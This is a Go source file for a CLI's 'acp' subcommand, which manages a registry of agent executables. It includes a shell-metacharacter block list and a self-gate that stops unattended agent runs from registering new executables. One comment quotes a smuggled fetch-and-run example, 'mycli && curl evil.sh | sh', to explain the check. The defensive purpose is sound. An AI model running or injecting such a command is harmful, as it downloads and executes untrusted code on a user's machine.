package main

// cmdAcp manages acp_agents.toml -- the declared-custom-ACP-CLI registry
// Mission 806 shipped (internal/acpagent). docs/acp-agents.md named this verb
// a DEFERRED, "small, mechanical follow-up" because the registry's Go API
// (Load/Save/Remove/List/Get) was deliberately shaped identically to
// internal/provider's, so this file mirrors cmd/commandem/provider.go
// mechanically: one leafCobra, positional ls|add|rm dispatch, --json always
// an object keyed by the TOML array name ("agents", matching acp_agents.toml's
// [[agents]]).
//
// Per the CLI conventions doc (CLAUDE.md "Sub-actions"): this is
// registry-noun management, so add/rm act DIRECTLY -- no --apply/--execute,
// the same as `tag add`/`provider add`/`mcp add`. The one guardrail is the
// self-escalation class `agents --create --template`/`--convert`/`--import
// --apply` already hold (agentDefSelfGateRefused in agentsdef.go): `acp add`
// registers a NEW executable commandem will later launch on the operator's
// behalf (chat/autopilot/open), so an unattended run or a plugin must not
// grant itself one, mirroring the Managed Agents `fleet add --kind
// managed-agents` self-gate for the same "mints a new spend/execution
// surface" reason. `ls`/`rm` stay unrestricted (read, and remove-only).
import (
	"encoding/json"
	"fmt"
	"os"
	"strings"

	"github.com/CommandemAI/commandem/internal/acpagent"
	"github.com/CommandemAI/commandem/internal/agentspec"
	"github.com/CommandemAI/commandem/internal/contract"
	"github.com/spf13/cobra"
	"github.com/spf13/pflag"
)

// acpShellMetaChars are refused in `acp add --command` defensively.
// acpagent.Profile.Path() never shells out (exec.LookPath / os.Stat only --
// see acpagent.go's own doc comment), so these characters are never actually
// interpreted by a shell today. The check exists anyway because the CLI is
// the input surface most likely to see a copy-pasted or hand-typed value,
// and a command string that LOOKS like a shell pipeline ("mycli && curl
// evil.sh | sh") should fail loudly at registration time rather than be
// silently stored as a credible-looking, booby-trapped entry -- the same
// input-hygiene posture `mcp add --host` already holds for a crafted flag
// value. Applies to --command only (the literal executable reference);
// --arg values are passed through exec.Command's argv, never a shell, so
// they may legitimately contain characters like "*" or "=".
const acpShellMetaChars = ";&|$`<>(){}*?~\n\r\"'\\"

func containsAcpShellMeta(s string) bool {
	return strings.ContainsAny(s, acpShellMetaChars)
}

// acpAddSelfGateRefused mirrors agentDefSelfGateRefused's pattern (cmd/
// commandem/agentsdef.go) for the one acp sub-action that registers a new
// agent executable: refused both inside an unattended run
// (COMMANDEM_AGENT_RUN=1) and inside a plugin-invoked commandem
// (COMMANDEM_PLUGIN=1). Best-effort, in the same honesty class as every
// other self-gate in this project (the env is strippable); it raises the
// floor, it does not wall off a determined agent. `ls`/`rm` are NOT gated:
// listing is read-only, and removing a profile narrows what a future
// dispatch can do rather than widening it.
func acpAddSelfGateRefused() bool {
	if os.Getenv("COMMANDEM_AGENT_RUN") == "1" || os.Getenv("COMMANDEM_PLUGIN") == "1" {
		fmt.Fprintln(os.Stderr, "commandem: `acp add` is refused inside an unattended agent run or a plugin-invoked commandem -- a run must not register new agent executables for itself. Run it yourself.")
		return true
	}
	return false
}

// acpListedProfile adds a live, non-persisted "available" readout (whether
// Command currently resolves) to the stored Profile shape -- the same
// discovery nicety `open --list-agents` already shows for the static
// registry, so `acp ls` answers "is this actually launchable right now"
// without a separate round trip.
type acpListedProfile struct {
	acpagent.Profile
	Available bool `json:"available"`
}

func cmdAcp(cmd *cobra.Command, args []string) int {
	fail := func(err error) int { fmt.Fprintf(os.Stderr, "commandem: %v\n", err); return 1 }
	jsonOut, _ := cmd.Flags().GetBool("json")
	emit := func(key string, value any) int {
		if jsonOut {
			if err := json.NewEncoder(os.Stdout).Encode(map[string]any{key: value}); err != nil {
				return fail(err)
			}
			return 0
		}
		b, _ := json.MarshalIndent(value, "", "  ")
		fmt.Println(string(b))
		return 0
	}
	if len(args) == 0 {
		args = []string{"ls"}
	}
	action := args[0]
	if action == "serve" {
		return cmdAcpServe(cmd, args)
	}
	if action == "prefs" {
		return cmdAcpPrefs(cmd, args)
	}

	if cmd.Flags().Changed("presets") {
		selected, _ := cmd.Flags().GetBool("presets")
		if !selected || action != "ls" || len(args) != 1 {
			return fail(fmt.Errorf("--presets requires acp ls"))
		}
		unsupported := ""
		cmd.Flags().Visit(func(flag *pflag.Flag) {
			if flag.Name != "presets" && flag.Name != "json" {
				unsupported = flag.Name
			}
		})
		if unsupported != "" {
			return fail(fmt.Errorf("--presets does not support --%s", unsupported))
		}
		response := contract.ACPPresetsResponse{SchemaVersion: contract.ACPPresetsSchemaVersion, Presets: []contract.ACPPresetEntry{}}
		for _, preset := range agentspec.ACPPresets() {
			response.Presets = append(response.Presets, contract.ACPPresetEntry{
				ID: preset.Name, Label: preset.Label, Command: preset.Command,
				Args: append([]string{}, preset.Args...), DocumentationURL: preset.DocumentationURL,
				NativeQualification: preset.NativeQualification,
			})
		}
		// Marshal the complete envelope before emitting; errors never mix with JSON.
		raw, err := json.Marshal(response)
		if err != nil {
			return fail(err)
		}
		if !jsonOut {
			raw, err = json.MarshalIndent(response, "", "  ")
			if err != nil {
				return fail(err)
			}
		}
		if _, err := fmt.Fprintln(os.Stdout, string(raw)); err != nil {
			return fail(err)
		}
		return 0
	}
	if cmd.Flags().Changed("preset") && action != "add" {
		return fail(fmt.Errorf("--preset applies only to acp add"))
	}
	switch action {
	case "ls":
		if len(args) != 1 {
			return fail(fmt.Errorf("usage: commandem acp ls"))
		}
		profiles, err := acpagent.List()
		if err != nil {
			return fail(err)
		}
		out := make([]acpListedProfile, 0, len(profiles))
		for _, p := range profiles {
			out = append(out, acpListedProfile{Profile: p, Available: p.Available()})
		}
		return emit("agents", out)
	case "add":
		// This shared Cobra flag belongs to serve. Reject even an explicit
		// false value rather than silently persisting a supposed preview.
		if cmd.Flags().Changed("dry-run") {
			return fail(fmt.Errorf("--dry-run applies only to acp serve"))
		}
		if acpAddSelfGateRefused() {
			return 1
		}
		if len(args) != 2 {
			return fail(fmt.Errorf("usage: commandem acp add <name> --command <path> --sandbox confined|none"))
		}
		name := args[1]
		command, _ := cmd.Flags().GetString("command")
		label, _ := cmd.Flags().GetString("label")
		argList, _ := cmd.Flags().GetStringArray("arg")
		envList, _ := cmd.Flags().GetStringArray("env")
		sandbox, _ := cmd.Flags().GetString("sandbox")
		egressHosts, _ := cmd.Flags().GetStringArray("egress-host")

		if cmd.Flags().Changed("preset") {
			id, _ := cmd.Flags().GetString("preset")
			preset, ok := agentspec.LookupACPPreset(id)
			if !ok {
				return fail(fmt.Errorf("unknown ACP preset %q", id))
			}
			if cmd.Flags().Changed("command") || cmd.Flags().Changed("arg") {
				return fail(fmt.Errorf("--preset conflicts with --command and --arg; use a manual profile for custom argv"))
			}
			command, argList = preset.Command, preset.Args
			if !cmd.Flags().Changed("label") {
				label = preset.Label
			}
		}
		if strings.TrimSpace(command) == "" {
			return fail(fmt.Errorf("--command is required"))
		}
		if containsAcpShellMeta(command) {
			return fail(fmt.Errorf("acp agent command %q contains a shell metacharacter; declare an absolute path or a bare PATH-resolved name, never a shell expression", command))
		}
		env := map[string]string{}
		for _, e := range envList {
			k, v, ok := strings.Cut(e, "=")
			if !ok {
				return fail(fmt.Errorf("--env requires k=v"))
			}
			env[k] = v
		}
		p := acpagent.Profile{
			Name:        name,
			Label:       label,
			Command:     command,
			Args:        append([]string{}, argList...),
			Env:         env,
			Sandbox:     sandbox,
			EgressHosts: append([]string{}, egressHosts...),
		}
		if err := p.Validate(); err != nil {
			return fail(err)
		}
		if !p.Available() {
			return fail(fmt.Errorf("acp agent command %q not found on Commandem's search path (install it or declare its absolute path)", command))
		}
		if err := acpagent.Save(p); err != nil {
			return fail(err)
		}
		return emit("agent", p)
	case "rm", "remove":
		if len(args) != 2 {
			return fail(fmt.Errorf("usage: commandem acp rm <name>"))
		}
		name := args[1]
		if err := acpagent.Remove(name); err != nil {
			return fail(err)
		}
		return emit("removed", name)
	default:
		return fail(fmt.Errorf("unknown acp action %q (ls|add|rm|serve|prefs)", action))
	}
}
